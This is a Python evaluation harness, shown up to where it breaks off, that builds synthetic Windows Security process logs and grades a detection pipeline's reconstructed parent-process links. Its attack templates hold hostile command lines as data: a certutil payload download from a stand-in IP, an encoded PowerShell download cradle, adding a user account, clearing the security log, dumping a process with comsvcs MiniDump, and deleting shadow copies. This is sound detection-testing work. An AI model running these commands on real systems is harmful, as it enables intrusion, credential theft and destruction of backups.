"""reconstructed_links -- the eval twin and gate for ADR-012 S13 "reconstructed" process links (proposal
``docs/proposals/2026-12-reconstructed-process-links.md`` sections 6.1, 6.3, 6.4; work package R5, synthetic half).

WHAT IS MEASURED
    A Windows estate WITHOUT Sysmon: Security 4688 (process start, PID + start time + parent PID + parent image) and,
    on some hosts, 4689 (process exit). No ProcessGuid exists, so ws4's ``lineage.py`` RECONSTRUCTS the parent of each
    start from host + PID + start time (proposal 3.3) and ws8 links an alert to its nearest alerted ancestor (3.6).
    Those links are labelled ``reconstructed`` and are never causal (ADR-012 S13 amendment).

    The SYSTEM UNDER TEST is the real pipeline: ws2 ``normalize_one`` (windows_eventlog parser) -> ws4 ``Detector``
    (tracker + rules) -> ws4 ``make_alert(lineage=...)`` -> a real ws8 ``Correlator``. The TRUTH is the builder's own
    process tree (``build``): every process object knows its real parent. The builder never imports ``lineage.py``
    or ``shared.causal_keys`` (twin circularity rule) and this evaluator does not need them either: an emitted
    identity hash is mapped back to a builder process through the ``self`` hash the tracker emitted for that
    process's own start, so the hash function stays opaque.

    The telemetry is SYNTHETIC and builder-authored: four hosts (two with exit auditing, two with 4688 only), a
    seeded PID pool small enough that PIDs are reused many times inside the run (PID churn), benign background
    process trees, and six attack storylines per host built from the 4688 rules (office spawns shell, encoded
    PowerShell, certutil download, net user /add, schtasks /create, wevtutil cl, comsvcs MiniDump, vssadmin delete
    shadows, sc create). A pass here is a SYNTHETIC grade: it proves the tracker and the linker do what the proposal
    says on data whose truth is known. It is not a real-capture grade (proposal 6.1: Sysmon-paired RD1 / B7 capture),
    which stays NOT TESTED in the claims register until that run exists.

TWO LEVELS
    tracker    every 4688 child: the 1-hop parent the tracker reconstructs (``alert_lineage(...)['ancestors'][0]``)
               against the builder's real parent. ``precision = correct / emitted``, ``recall = correct / gradable``
               (gradable: the real parent's 4688 is in the stream), ``coverage = children with a link / all
               children``, all with Wilson 95 % intervals, per grade (``lifetime_tracked`` / ``lifetime_untracked``)
               and source family (``win_security``) and per host. THE GATE (6.4) is graded here.
    ancestor   every ws8 ``links[]`` entry with basis ``process_reconstructed`` against the builder's nearest alerted
               ancestor within 8 hops (3.6), precision per hop bucket (1, 2, 3+) and recall. Reported, not gated
               (6.4: "precision also printed per hop bucket").

THE GATE (proposal 6.4, owner answer 7; numbers are the owner's, never tuned here), per (family, grade) cell:
    * n >= 300 emitted links, from >= 2 hosts, no host above 60 % of the cell;
    * precision Wilson 95 % lower bound >= 0.95;
    * every gating control below behaves as stated.
    Below n the cell is ``insufficient_n`` with its reasons, never a score and never a pass.

CONTROLS (proposal 6.3; checks fixed in code BEFORE the storylines were measured with them, a control that does not
do what the table says is reported as a finding, never re-tuned):

    control              level     what it does                                  must happen
    -------------------  --------  --------------------------------------------  -------------------------------------
    mirror               raw       reverse event times per host                  emitted tracker links <= 5 % of
                                                                                 baseline ("collapse to ~0")
    swap                 raw       exchange the start times of one real          that pair is not linked; every other
                                   parent/child pair per host                    child's outcome is unchanged
    shift_1h             raw       every time + 1 h                              every child's outcome and grade, and
                                                                                 the ws8 link set, identical
    pid_shuffle          raw       permute PIDs among the processes of a host    pooled precision <= 0.25 x baseline
                                   (start and exit carry the new PID, children   (no emitted link counts as 0)
                                   keep naming the old one), times kept
    pid_compress         raw       re-allocate every PID from a pool of 64       every cell with n >= 300 keeps the
                                   values in time order, most recently freed     precision gate; at least one cell is
                                   first (maximal legitimate reuse; a PID is     graded; reject counts per check printed
                                   never held by two live processes)
    pid_compress_overlap raw       remap every PID modulo 64 (two LIVE holders   REPORTED (no pass/fail): a state no real
                                   of one PID, impossible on a real host)        host produces; shows the boundary
    drop_exits           raw       delete every 4689                             every emitted link lifetime_untracked;
                                                                                 the precision delta is printed
    drop_parent_starts   raw       delete a seeded 20 % of the 4688s             recall against the BASELINE gradable
                                                                                 set drops; pooled precision does not
                                                                                 drop by more than 0.01
    arrival_jitter       delivery  reorder delivery per host by up to 1/10/60 s  REPORTED per level (no pass/fail);
                                   (event times unchanged)                       ``holds_at`` names the largest level
                                                                                 that still meets the precision bar
    state_loss           tracker   restart the tracker (fresh ws4 Detector)      zero links for a child that predates
                                   mid-stream                                    warm_since + 60 s on its host; pooled
                                                                                 precision does not drop by > 0.01
    clock_step           raw       step one host's clock back 30 s mid-stream    no link across the step on that host;
                                                                                 ``lineage_clock_step_total`` >= 1
    cross_host           raw       copy host A's stream onto host B's name       scope observed (per-sender tokens):
                                   from a second sender                          zero links between the two streams;
                                                                                 the asserted-scope count is REPORTED
    ancestor_chain       raw+truth (a) delete one intermediate start, (b) one   (a), (b): no ws8 link reaches past the
                                   intermediate with a wrong ParentProcessName,  broken hop; (c): no link; (d): only the
                                   (c) a 9-level chain alerted at both ends,     nearer ancestor is linked
                                   (d) two alerted ancestors at two depths
    alert_mirror /       alert     as B3 (link_order_controls) on the alert      the reconstructed link set is unchanged
    alert_swap /                   times ws8 reads                               (mirror, shift) or the swapped link is
    alert_shift_1h                                                               ``conflict`` (swap); forward links flip
                                                                                 under mirror; never labelled causal
    never_causal         every run every ws8 link on these streams has basis     a ``tier_leak`` mutant (ws8 labels the
                                   ``process_reconstructed`` and every 1-link    basis process_tree) turns it red
                                   path is labelled ``reconstructed``            (test_reconstructed_links.py)

Control history (claim exactly): the first construction of ``pid_compress`` (a modulo-64 remap) put two LIVE
processes on one PID, a state no Windows host produces; the untracked cell fell to precision 0.936 (Wilson lower bound
0.923) under it. It is kept as the reported ``pid_compress_overlap`` row and the gating ``pid_compress`` re-allocates
PIDs from 64 values in time order. ``swap`` first picked a parent inside the 60 s cold-host window (so the swap moved it
out and changed its own outcome) and ``drop_parent_starts`` first measured recall over the shrunken gradable set (so it
could not drop); both were construction bugs of the control, fixed before any threshold was touched. The first builder
allocated the storyline PIDs after the background churn, so 43 PIDs had two live holders (a state no host produces;
it cost two ancestor links); allocation is now interval-checked and the test asserts zero overlaps.

Everything is deterministic: seeded ``random.Random``, fixed ordering, no wall clock. ws2 / ws4 are loaded under
unique module names, never as ``sys.modules['main']`` (the report.py collision rule); ws8 through
``key_controls.ws8_module``.
"""
from __future__ import annotations

import copy
import importlib.util
import os
import random
import sys
from collections import Counter
from pathlib import Path
from typing import Any, Callable, Optional

ROOT = Path(__file__).resolve().parents[2]
TWIN = Path(__file__).resolve().parent
SERVICES = ROOT / "services"
for _p in (str(TWIN), str(SERVICES)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

from causal_order import wilson_interval  # noqa: E402  (stdlib-only, import-pure)

FAMILY = "win_security"
GRADES = ("lifetime_tracked", "lifetime_untracked")
BASIS = "process_reconstructed"
MAX_HOPS = 8
#: proposal 4.4 lag guard; test_reconstructed_links.py asserts it equals ws4 lineage.LAG_GUARD_MS.
LAG_GUARD_MS = 60_000

# The gate (proposal 6.4, owner answer 7).
MIN_N = 300
MIN_HOSTS = 2
MAX_HOST_SHARE = 0.60
MIN_PRECISION_LB = 0.95
# Control bars (fixed with the table above).
MIRROR_MAX_FRACTION = 0.05
SHUFFLE_COLLAPSE_FRACTION = 0.25
PRECISION_TOLERANCE = 0.01
DROP_START_FRACTION = 0.20
JITTER_LEVELS_S = (1, 10, 60)
COMPRESS_VALUES = 64

T0 = 1_796_112_000_000  # 2026-12-01T08:00:00Z
S = 1000
MIN = 60 * S
HOUR_MS = 3_600_000
TENANT = "default"
COPY_SHIPPER = "10.20.9.99"

#: (name, shipper ip, exit auditing on?). A host is a distinct machine (owner amendment 6.4).
HOSTS = (
    ("FIN-WKS-1", "10.20.1.11", True),
    ("FIN-WKS-2", "10.20.1.12", True),
    ("OPS-SRV-1", "10.20.1.21", False),
    ("OPS-SRV-2", "10.20.1.22", False),
)

W = "c:\\windows\\system32\\"
IMG = {
    "wininit": W + "wininit.exe", "userinit": W + "userinit.exe", "services": W + "services.exe",
    "svchost": W + "svchost.exe", "explorer": "c:\\windows\\explorer.exe", "taskhostw": W + "taskhostw.exe",
    "wmiprvse": W + "wbem\\wmiprvse.exe", "wermgr": W + "wermgr.exe", "msiexec": W + "msiexec.exe",
    "notepad": W + "notepad.exe", "msedge": "c:\\program files (x86)\\microsoft\\edge\\application\\msedge.exe",
    "cmd": W + "cmd.exe", "ping": W + "ping.exe", "whoami": W + "whoami.exe", "ipconfig": W + "ipconfig.exe",
    "findstr": W + "findstr.exe", "conhost": W + "conhost.exe", "calc": W + "calc.exe",
    "word": "c:\\program files\\microsoft office\\root\\office16\\winword.exe",
    "powershell": W + "windowspowershell\\v1.0\\powershell.exe", "certutil": W + "certutil.exe",
    "net": W + "net.exe", "schtasks": W + "schtasks.exe", "wevtutil": W + "wevtutil.exe",
    "rundll32": W + "rundll32.exe", "vssadmin": W + "vssadmin.exe", "sc": W + "sc.exe",
}
#: Benign children per spawner image: (child, min life s, max life s, command line, weight).
BENIGN = {
    "explorer": [("notepad", 30, 900, "notepad.exe c:\\users\\amy\\notes.txt", 3),
                 ("msedge", 60, 1800, "msedge.exe --no-startup-window", 3),
                 ("cmd", 20, 400, "cmd.exe", 3), ("calc", 10, 300, "calc.exe", 1)],
    "svchost": [("wmiprvse", 5, 240, "wmiprvse.exe -secured -embedding", 3),
                ("wermgr", 1, 20, "wermgr.exe -upload", 2), ("taskhostw", 30, 600, "taskhostw.exe", 2)],
    "services": [("svchost", 60, 900, "svchost.exe -k netsvcs -p", 3), ("msiexec", 5, 120, "msiexec.exe /v", 1)],
    "cmd": [("ping", 1, 6, "ping -n 2 10.20.0.1", 3), ("whoami", 0, 2, "whoami /groups", 2),
            ("ipconfig", 0, 2, "ipconfig /all", 2), ("findstr", 0, 3, "findstr /i error c:\\logs\\app.log", 2),
            ("cmd", 5, 120, "cmd.exe /c dir c:\\logs", 1)],
    "msedge": [("msedge", 20, 600, "msedge.exe --type=renderer", 4)],
    "taskhostw": [("conhost", 1, 30, "conhost.exe 0xffffffff -forcev1", 1)],
}
SPAWN_WEIGHTS = {"explorer": 3, "svchost": 3, "services": 2, "cmd": 3, "msedge": 2, "taskhostw": 1}

ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
#: Attack templates: (key, parent key or root name, image key, command line, offset s, life s).
#: ``@explorer`` / ``@services`` are the host's long-lived roots.
TEMPLATES = {
    "macro": [
        ("word", "@explorer", "word", "winword.exe /n c:\\users\\amy\\downloads\\invoice.docm", 0, 600),
        ("c1", "word", "cmd", "cmd.exe /c powershell -nop", 4, 120),
        ("p1", "c1", "powershell", f"powershell.exe -nop -w hidden -e {ENC}", 6, 100),
        ("c2", "p1", "cmd", "cmd.exe /c stage", 9, 30),
        ("cu", "c2", "certutil", "certutil.exe -urlcache -split -f http://203.0.113.9/a.bin c:\\users\\public\\a.bin",
         12, 3),
        ("nu", "p1", "net", "net.exe user backup Winter2026! /add", 20, 2),
    ],
    "ops": [
        ("c1", "@explorer", "cmd", "cmd.exe /k", 0, 170),
        ("st", "c1", "schtasks", "schtasks.exe /create /tn upd /tr c:\\users\\public\\u.exe /sc onlogon", 5, 2),
        ("p1", "c1", "powershell", f"powershell.exe -nop -e {ENC}", 8, 150),
        ("c2", "p1", "cmd", "cmd.exe /c", 10, 120),
        ("c3", "c2", "cmd", "cmd.exe /c", 12, 100),
        ("wv", "c3", "wevtutil", "wevtutil.exe cl security", 15, 2),
        ("rd", "c3", "rundll32", "rundll32.exe c:\\windows\\system32\\comsvcs.dll, minidump 624 c:\\users\\public\\l.dmp full",
         20, 5),
    ],
    "ransom": [
        ("c1", "@services", "cmd", "cmd.exe /c", 0, 170),
        ("p1", "c1", "powershell", f"powershell.exe -e {ENC}", 3, 160),
        # 8 hops p1 -> vss (7 unalerted cmd in between): linked, hops 8
        *[(f"a{i}", "p1" if i == 0 else f"a{i - 1}", "cmd", "cmd.exe /c", 5 + i, 150 - i) for i in range(7)],
        ("vss", "a6", "vssadmin", "vssadmin.exe delete shadows /all /quiet", 14, 3),
        # 9 hops p1 -> sc (8 unalerted cmd in between): no link (8-hop cap, control c)
        *[(f"b{i}", "p1" if i == 0 else f"b{i - 1}", "cmd", "cmd.exe /c", 20 + i, 130 - i) for i in range(8)],
        ("sc", "b7", "sc", "sc.exe create upd binpath= c:\\users\\public\\u.exe", 30, 2),
    ],
}
#: Six storylines per host: (minute offset, template).
STORYLINES = ((20, "macro"), (32, "ops"), (44, "ransom"), (56, "macro"), (68, "ops"), (80, "ransom"))


# ---------------------------------------------------------------------------
# Builder (truth). Never imports the system under test.
# ---------------------------------------------------------------------------
def _proc(procs: dict, host: str, n: int, pid: int, parent: Optional[str], image: str, ppid: Optional[int],
          parent_image: Optional[str], cmd: str, start: int, end: Optional[int], user: str, tag: str = "") -> str:
    pid_key = f"{host}/p{n:05d}"
    procs[pid_key] = {"id": pid_key, "host": host, "pid": pid, "parent": parent, "image": image, "ppid": ppid,
                      "parent_image": parent_image, "cmd": cmd, "start": start, "end": end, "user": user,
                      "tag": tag, "children": []}
    if parent is not None:
        procs[parent]["children"].append(pid_key)
    return pid_key


class _PidPool:
    """Windows-like PID allocation from a small pool of multiples of 4: a PID is free again the moment its holder
    exits, and never held by two live processes (interval check, so allocation order need not be time order)."""

    def __init__(self, rng: random.Random, size: int = 160):
        self.rng = rng
        self.values = [4 * k for k in range(100, 100 + size)]
        self.held: dict = {v: [] for v in self.values}   # pid -> [(start, end)]

    def take(self, start: int, end: Optional[int]) -> int:
        e = end if end is not None else 10 ** 15
        free = [v for v in self.values if all(not (s <= e and start <= x) for s, x in self.held[v])]
        pid = free[self.rng.randrange(len(free))]
        self.held[pid].append((start, e))
        return pid


def build(seed: int = 7, minutes: int = 90) -> dict:
    """The synthetic estate: ``{"procs": {id: proc}, "records": [record...], "hosts": [...], "storylines": [...]}``.

    A record is ``{op, proc, host, t, pid, ppid, image, parent_image, cmd, user, exit_audit, seq}``; ``to_raw`` turns
    it into the Windows Security JSON the ws2 parser reads. Truth lives on the process objects only."""
    procs: dict = {}
    storylines: list = []
    end_t = T0 + minutes * MIN
    for hi, (host, _ip, _exits) in enumerate(HOSTS):
        rng = random.Random(seed * 1009 + hi)
        pool = _PidPool(rng)
        n = 0

        def new(parent, image_key, cmd, start, life_ms, user, tag=""):
            nonlocal n
            par = procs[parent] if parent else None
            end = start + life_ms if life_ms is not None else None
            if par is not None and par["end"] is not None and end is not None:
                end = min(end, par["end"] + rng.randint(0, 3) * S)   # a child may outlive its parent briefly
            pid = pool.take(start, end)
            key = _proc(procs, host, n, pid, parent, IMG[image_key], par["pid"] if par else None,
                        par["image"] if par else None, cmd, start, end, user, tag)
            n += 1
            return key

        # boot: parents of the roots are never seen (wininit / userinit records are not in the stream)
        services = new(None, "services", "services.exe", T0, None, "SYSTEM", "root")
        procs[services]["ppid"], procs[services]["parent_image"] = 0x234, IMG["wininit"]
        explorer = new(None, "explorer", "explorer.exe", T0 + 5 * S, None, "amy", "root")
        procs[explorer]["ppid"], procs[explorer]["parent_image"] = 0x2e8, IMG["userinit"]
        roots = {"services": services, "explorer": explorer}
        svc = [new(services, "svchost", "svchost.exe -k netsvcs -p", T0 + (10 + 3 * i) * S, None, "SYSTEM", "root")
               for i in range(4)]
        # background churn
        t = T0 + 30 * S
        while t < end_t:
            t += rng.randint(3, 12) * S + rng.randint(0, 999)
            live = [k for k in procs if procs[k]["host"] == host and procs[k]["start"] < t
                    and (procs[k]["end"] is None or procs[k]["end"] > t + 2 * S)
                    and _kind(procs[k]["image"]) in SPAWN_WEIGHTS and procs[k]["tag"] != "attack"]
            if not live:
                continue
            weights = [SPAWN_WEIGHTS[_kind(procs[k]["image"])] for k in live]
            parent = rng.choices(live, weights=weights)[0]
            options = BENIGN[_kind(procs[parent]["image"])]
            child, lo, hi_s, cmd, _w = rng.choices(options, weights=[o[4] for o in options])[0]
            life = rng.randint(lo * S, hi_s * S + 999)
            new(parent, child, cmd, t, life, procs[parent]["user"])
        # attack storylines
        for si, (minute, tname) in enumerate(STORYLINES):
            base = T0 + minute * MIN + rng.randint(0, 20) * S
            keys: dict = {}
            for key, pkey, image_key, cmd, off, life in TEMPLATES[tname]:
                parent = roots[pkey[1:]] if pkey.startswith("@") else keys[pkey]
                user = "SYSTEM" if roots.get("services") == parent or procs[parent]["user"] == "SYSTEM" else "amy"
                keys[key] = new(parent, image_key, cmd, base + off * S + rng.randint(0, 400), life * S, user,
                                "attack")
            storylines.append({"host": host, "index": si, "template": tname, "procs": keys})
        _ = svc
    records = []
    for p in procs.values():
        records.append(_record("start", p))
        exit_audit = dict((h, e) for h, _i, e in HOSTS)[p["host"]]
        if exit_audit and p["end"] is not None and p["end"] <= end_t + 30 * MIN:
            records.append(_record("exit", p))
    records.sort(key=lambda r: (r["t"], r["host"], r["op"] == "start", r["proc"]))
    for i, r in enumerate(records):
        r["seq"] = i
    return {"procs": procs, "records": records, "hosts": [h for h, _i, _e in HOSTS], "storylines": storylines,
            "seed": seed, "minutes": minutes}


def _kind(image: str) -> str:
    for k, v in IMG.items():
        if v == image:
            return k
    return ""


def _record(op: str, p: dict) -> dict:
    return {"op": op, "proc": p["id"], "host": p["host"], "t": p["start"] if op == "start" else p["end"],
            "pid": p["pid"], "ppid": p["ppid"], "image": p["image"], "parent_image": p["parent_image"],
            "cmd": p["cmd"], "user": p["user"], "stream": "orig", "shipper": dict((h, i) for h, i, _e in HOSTS)[p["host"]]}


def to_raw(r: dict) -> dict:
    """Windows Security JSON (the shape the ws2 windows_eventlog parser reads)."""
    base = {"TimeCreated": r["t"], "Computer": r["host"], "SubjectUserName": r["user"],
            "SubjectDomainName": "NT AUTHORITY" if r["user"] == "SYSTEM" else "CORP"}
    if r["op"] == "start":
        return {**base, "EventID": 4688, "NewProcessId": hex(r["pid"]),
                "ProcessId": hex(r["ppid"]) if r["ppid"] is not None else "0x0",
                "NewProcessName": _display(r["image"]), "ParentProcessName": _display(r["parent_image"] or ""),
                "CommandLine": r["cmd"]}
    return {**base, "EventID": 4689, "ProcessId": hex(r["pid"]), "ProcessName": _display(r["image"]),
            "Status": "0x0"}


def _display(path: str) -> str:
    """Windows writes paths in their own case; the parser lowercases them for lineage."""
    return path.replace("c:\\windows", "C:\\Windows").replace("system32", "System32")


# ---------------------------------------------------------------------------
# The real pipeline
# ---------------------------------------------------------------------------
_MODS: dict = {}


def _load(name: str, path: Path, extra: Path):
    mod = sys.modules.get(name)
    if mod is not None:
        return mod
    if str(extra) not in sys.path:
        sys.path.insert(0, str(extra))
    spec = importlib.util.spec_from_file_location(name, path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot locate {path}")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[name] = mod
    spec.loader.exec_module(mod)
    return mod


def ws2_module():
    os.environ.setdefault("BUS_BACKEND", "memory")
    return _load("ws2_main_reconstructed", SERVICES / "ws2-normalization" / "main.py", SERVICES / "ws2-normalization")


def ws4_module():
    os.environ.setdefault("BUS_BACKEND", "memory")
    return _load("ws4_main_reconstructed", SERVICES / "ws4-detection" / "main.py", SERVICES / "ws4-detection")


def ws8_module():
    import key_controls as kc  # noqa: PLC0415
    return kc.ws8_module()


def _iid(r: dict) -> str:
    return f"rl|{r['stream']}|{r['proc']}|{r['op']}"


def _pkey(r: dict) -> str:
    """The process identity of a record inside its stream (a copied stream is a different process set)."""
    return r["proc"] if r["stream"] == "orig" else f"{r['stream']}:{r['proc']}"


def run_pipeline(records: list, *, auth: bool = False, restart_at: Optional[int] = None,
                 delivery: Optional[Callable[[dict], Any]] = None) -> dict:
    """Feed ``records`` through ws2 -> ws4 (tracker + rules) and capture, per start, the tracker's reconstructed
    1-hop parent, plus the alerts (with ``lineage``) for ws8.

    ``delivery`` orders the records (default: by event time); ``restart_at`` replaces the ws4 Detector by a fresh
    one at that delivery time (``state_loss``); ``auth`` stamps a per-shipper token (scope ``observed``)."""
    ws2, ws4 = ws2_module(), ws4_module()
    order = sorted(records, key=delivery or (lambda r: (r["t"], r["seq"])))
    det = ws4.Detector(plugin_rule_dirs=[])
    selfmap: dict = {}        # self hash -> process key
    pred: dict = {}           # child process key -> (parent process key or "?", grade, ancestors)
    seen: set = set()         # process keys whose start reached the tracker
    alerts: list = []
    warm: dict = {}           # host/stream -> first delivery time after the restart
    restarted = False
    metrics: list = []
    for r in order:
        if restart_at is not None and not restarted and r["t"] >= restart_at:
            metrics.append(det.metrics())
            det = ws4.Detector(plugin_rule_dirs=[])
            restarted = True
        if restarted:
            warm.setdefault((r["stream"], r["host"]), r["t"])
        e, errs = ws2.normalize_one({"source_type": "windows_eventlog", "raw": to_raw(r),
                                     "meta": {"received_at": r["t"] // 1000, "ingest_id": _iid(r),
                                              "shipper_ip": r["shipper"]}})
        if e is None:
            raise RuntimeError(f"ws2 rejected a builder record {_iid(r)}: {errs}")
        if auth:
            e.setdefault("siem", {}).setdefault("sender", {})["auth"] = {"method": "token",
                                                                       "id": f"shipper-{r['shipper']}"}
        e2, matched, _ = det.process(copy.deepcopy(e))
        if r["op"] != "start":
            continue
        k = _pkey(r)
        seen.add(k)
        lin = det.alert_lineage(e2)
        if lin is None:
            continue
        selfmap[lin["self"]] = k
        if lin["ancestors"]:
            a0 = lin["ancestors"][0]
            pred[k] = (selfmap.get(a0["h"], "?"), a0["grade"],
                       [(selfmap.get(a["h"], "?"), a["hops"], a["grade"]) for a in lin["ancestors"]])
        for rule in matched:
            alerts.append(ws4.make_alert(e2, rule, e2["siem"]["score"], lineage=lin))
    metrics.append(det.metrics())
    return {"pred": pred, "seen": seen, "alerts": alerts, "metrics": metrics, "warm": warm,
            "restart_at": restart_at}


def correlate(alerts: list, ws8=None) -> tuple:
    """A real ws8 Correlator over ``alerts``: ``(links, graphs)``, links de-duplicated, graphs per incident."""
    ws8 = ws8 or ws8_module()
    times = [a.get("time") for a in alerts if isinstance(a.get("time"), int)]
    now_ms = (max(times) if times else 0) + HOUR_MS
    corr = ws8.Correlator(ws8.DequeWindowCounter(), allowlist=ws8.Allowlist([]), now_fn=lambda: now_ms / 1000.0)
    ids: set = set()
    for a in alerts:
        for inc in corr.ingest_alert(copy.deepcopy(a)):
            ids.add(inc["incident_id"])
    links, graphs, seen = [], {}, set()
    for iid in sorted(ids):
        g = corr.incident_graph(iid) or {}
        graphs[iid] = g
        for lk in g.get("links") or []:
            ident = (lk.get("from_event_id"), lk.get("to_event_id"), lk.get("basis"))
            if ident not in seen:
                seen.add(ident)
                links.append(lk)
    return links, graphs


# ---------------------------------------------------------------------------
# Grading
# ---------------------------------------------------------------------------
def _rate(k: int, n: int) -> dict:
    return {"value": round(k / n, 4) if n else None, "k": k, "n": n, "wilson95": wilson_interval(k, n)}


def _truth_parent(world: dict, key: str) -> Optional[str]:
    stream, _, proc = key.rpartition(":") if ":" in key else ("orig", "", key)
    parent = world["procs"][proc]["parent"]
    if parent is None:
        return None
    return parent if stream == "orig" else f"{stream}:{parent}"


def _host_of(world: dict, key: str) -> str:
    return world["procs"][key.rpartition(":")[2]]["host"]


def grade_tracker(world: dict, records: list, run: dict) -> dict:
    """Tracker level (proposal 6.1 metrics) per (family, grade) cell, per host, pooled."""
    present = {_pkey(r) for r in records if r["op"] == "start"}
    children = [k for k in sorted(run["seen"])]
    gradable = [k for k in children if (_truth_parent(world, k) or "") in present]
    cells: dict = {g: {"n": 0, "correct": 0, "hosts": Counter(), "wrong_hosts": Counter()} for g in GRADES}
    per_host: dict = {}
    correct_total = 0
    for k, (got, grade, _anc) in sorted(run["pred"].items()):
        ok = got == _truth_parent(world, k)
        cell = cells.setdefault(grade, {"n": 0, "correct": 0, "hosts": Counter(), "wrong_hosts": Counter()})
        host = _host_of(world, k)
        cell["n"] += 1
        cell["correct"] += ok
        cell["hosts"][host] += 1
        if not ok:
            cell["wrong_hosts"][host] += 1
        ph = per_host.setdefault(host, {"emitted": 0, "correct": 0})
        ph["emitted"] += 1
        ph["correct"] += ok
        correct_total += ok
    correct_gradable = sum(1 for k in gradable if k in run["pred"] and run["pred"][k][0] == _truth_parent(world, k))
    out_cells = {}
    for g, c in cells.items():
        out_cells[f"{FAMILY}/{g}"] = {"n": c["n"], "precision": _rate(c["correct"], c["n"]),
                                      "hosts": dict(sorted(c["hosts"].items())),
                                      "wrong_by_host": dict(sorted(c["wrong_hosts"].items()))}
    return {
        "children": len(children), "gradable": len(gradable), "emitted": len(run["pred"]),
        "precision": _rate(correct_total, len(run["pred"])),
        "recall": _rate(correct_gradable, len(gradable)),
        "coverage": _rate(len(run["pred"]), len(children)),
        "cells": out_cells,
        "per_host": {h: {**v, "precision": _rate(v["correct"], v["emitted"])["value"]}
                     for h, v in sorted(per_host.items())},
    }


def _event_proc(event_id: str) -> Optional[str]:
    parts = str(event_id).split("|")
    if len(parts) != 4 or parts[0] != "rl":
        return None
    return parts[2] if parts[1] == "orig" else f"{parts[1]}:{parts[2]}"


def ancestor_truth(world: dict, records: list, alerted: set, broken: frozenset = frozenset()) -> dict:
    """``{child: (ancestor, hops, gradable, reason)}`` for every alerted child that has an alerted ancestor within
    MAX_HOPS on its REAL chain. ``broken`` names processes whose start is missing or tampered: a truth link through
    one is non-gradable (the tracker must stop there)."""
    present = {_pkey(r) for r in records if r["op"] == "start"}
    out = {}
    for x in sorted(alerted):
        cur, path = x, []
        for hops in range(1, MAX_HOPS + 1):
            par = _truth_parent(world, cur)
            if par is None:
                break
            path.append(par)
            if par in alerted:
                inter = path[:-1]
                bad = [p for p in [x, *inter, par] if p not in present] + [p for p in [x, *inter] if p in broken]
                out[x] = (par, hops, not bad, "chain_start_missing_or_broken" if bad else "")
                break
            cur = par
    return out


def grade_ancestors(world: dict, records: list, run: dict, links: list,
                    broken: frozenset = frozenset()) -> dict:
    alerted = {p for p in (_event_proc((a.get("event_ids") or [a.get("alert_id")])[0]) for a in run["alerts"])
               if p is not None}
    truth = ancestor_truth(world, records, alerted, broken)
    gradable = {(a, x) for x, (a, _h, g, _r) in truth.items() if g}
    emitted = []
    for lk in links:
        if lk.get("basis") != BASIS:
            continue
        emitted.append((_event_proc(lk.get("from_event_id")), _event_proc(lk.get("to_event_id")),
                        lk.get("hops"), lk.get("grade")))
    buckets: dict = {}
    matched = 0
    wrong = []
    for f, t, hops, grade in emitted:
        b = "3+" if isinstance(hops, int) and hops >= 3 else str(hops)
        slot = buckets.setdefault(b, [0, 0])
        slot[1] += 1
        if (f, t) in gradable:
            slot[0] += 1
            matched += 1
        else:
            wrong.append({"from": f, "to": t, "hops": hops, "grade": grade})
    got = {(f, t) for f, t, _h, _g in emitted}
    missed = sorted(f"{a}->{x}" for a, x in gradable if (a, x) not in got)
    return {"alerted": len(alerted), "truth": len(truth), "gradable": len(gradable), "emitted": len(emitted),
            "missed": missed[:20],
            "precision": _rate(matched, len(emitted)), "recall": _rate(matched, len(gradable)),
            "by_hop": {b: _rate(k, n) for b, (k, n) in sorted(buckets.items())},
            "non_gradable": sorted(f"{a}->{x}" for x, (a, _h, g, _r) in truth.items() if not g),
            "wrong": wrong[:20], "emitted_pairs": sorted((f or "", t or "") for f, t, _h, _g in emitted)}


def never_causal(links: list, graphs: dict, ws8=None) -> dict:
    """Every ws8 link on these streams is a reconstructed one and every 1-link path reads ``reconstructed``. These
    streams carry no producer key, so ANY other keyed basis is a tier leak."""
    ws8 = ws8 or ws8_module()
    other = sorted({lk.get("basis") for lk in links if lk.get("basis") != BASIS})
    labels: Counter = Counter()
    for g in graphs.values():
        for lk in g.get("links") or []:
            labels[ws8.causal_path_label(g, [lk.get("from_event_id"), lk.get("to_event_id")]).get("label")] += 1
    ok = not other and set(labels) <= {"reconstructed"} and sum(labels.values()) > 0
    return {"ok": ok, "other_bases": other, "path_labels": dict(sorted(labels.items()))}


def gate(tracker: dict, controls_ok: bool) -> dict:
    """Proposal 6.4 per (family, grade) cell."""
    cells = {}
    for name, c in tracker["cells"].items():
        reasons = []
        hosts = c["hosts"]
        share = round(max(hosts.values()) / c["n"], 4) if c["n"] else None
        if c["n"] < MIN_N:
            reasons.append(f"n {c['n']} < {MIN_N}")
        if len(hosts) < MIN_HOSTS:
            reasons.append(f"hosts {len(hosts)} < {MIN_HOSTS}")
        if share is not None and share > MAX_HOST_SHARE:
            reasons.append(f"max host share {share} > {MAX_HOST_SHARE}")
        lb = (c["precision"]["wilson95"] or (None, None))[0]
        if reasons:
            verdict, failures = "insufficient_n", []
        else:
            failures = []
            if lb is None or lb < MIN_PRECISION_LB:
                failures.append(f"precision Wilson lower bound {lb} < {MIN_PRECISION_LB}")
            if not controls_ok:
                failures.append("a gating control did not behave as stated")
            verdict = "fail" if failures else "pass"
        cells[name] = {"verdict": verdict, "reasons": reasons, "failures": failures, "n": c["n"],
                       "hosts": len(hosts), "max_host_share": share, "precision": c["precision"]["value"],
                       "precision_lb": None if lb is None else round(lb, 4)}
    return {"cells": cells, "controls_ok": controls_ok,
            "thresholds": {"min_n": MIN_N, "min_hosts": MIN_HOSTS, "max_host_share": MAX_HOST_SHARE,
                           "min_precision_lb": MIN_PRECISION_LB}}


# ---------------------------------------------------------------------------
# Controls (each takes the world + records and returns a perturbed record list and its info)
# ---------------------------------------------------------------------------
def _copy(records: list) -> list:
    return [dict(r) for r in records]


def ctl_mirror(records: list) -> list:
    out = _copy(records)
    for host in {r["host"] for r in out}:
        ts = [r["t"] for r in out if r["host"] == host]
        lo, hi = min(ts), max(ts)
        for r in out:
            if r["host"] == host:
                r["t"] = lo + hi - r["t"]
    return out


def ctl_shift(records: list, delta: int = HOUR_MS) -> list:
    out = _copy(records)
    for r in out:
        r["t"] += delta
    return out


def pick_swap_pairs(world: dict, records: list, base_pred: dict) -> list:
    """One (parent, child) per host: parent is a child of a never-exiting root and has exactly one child, the child
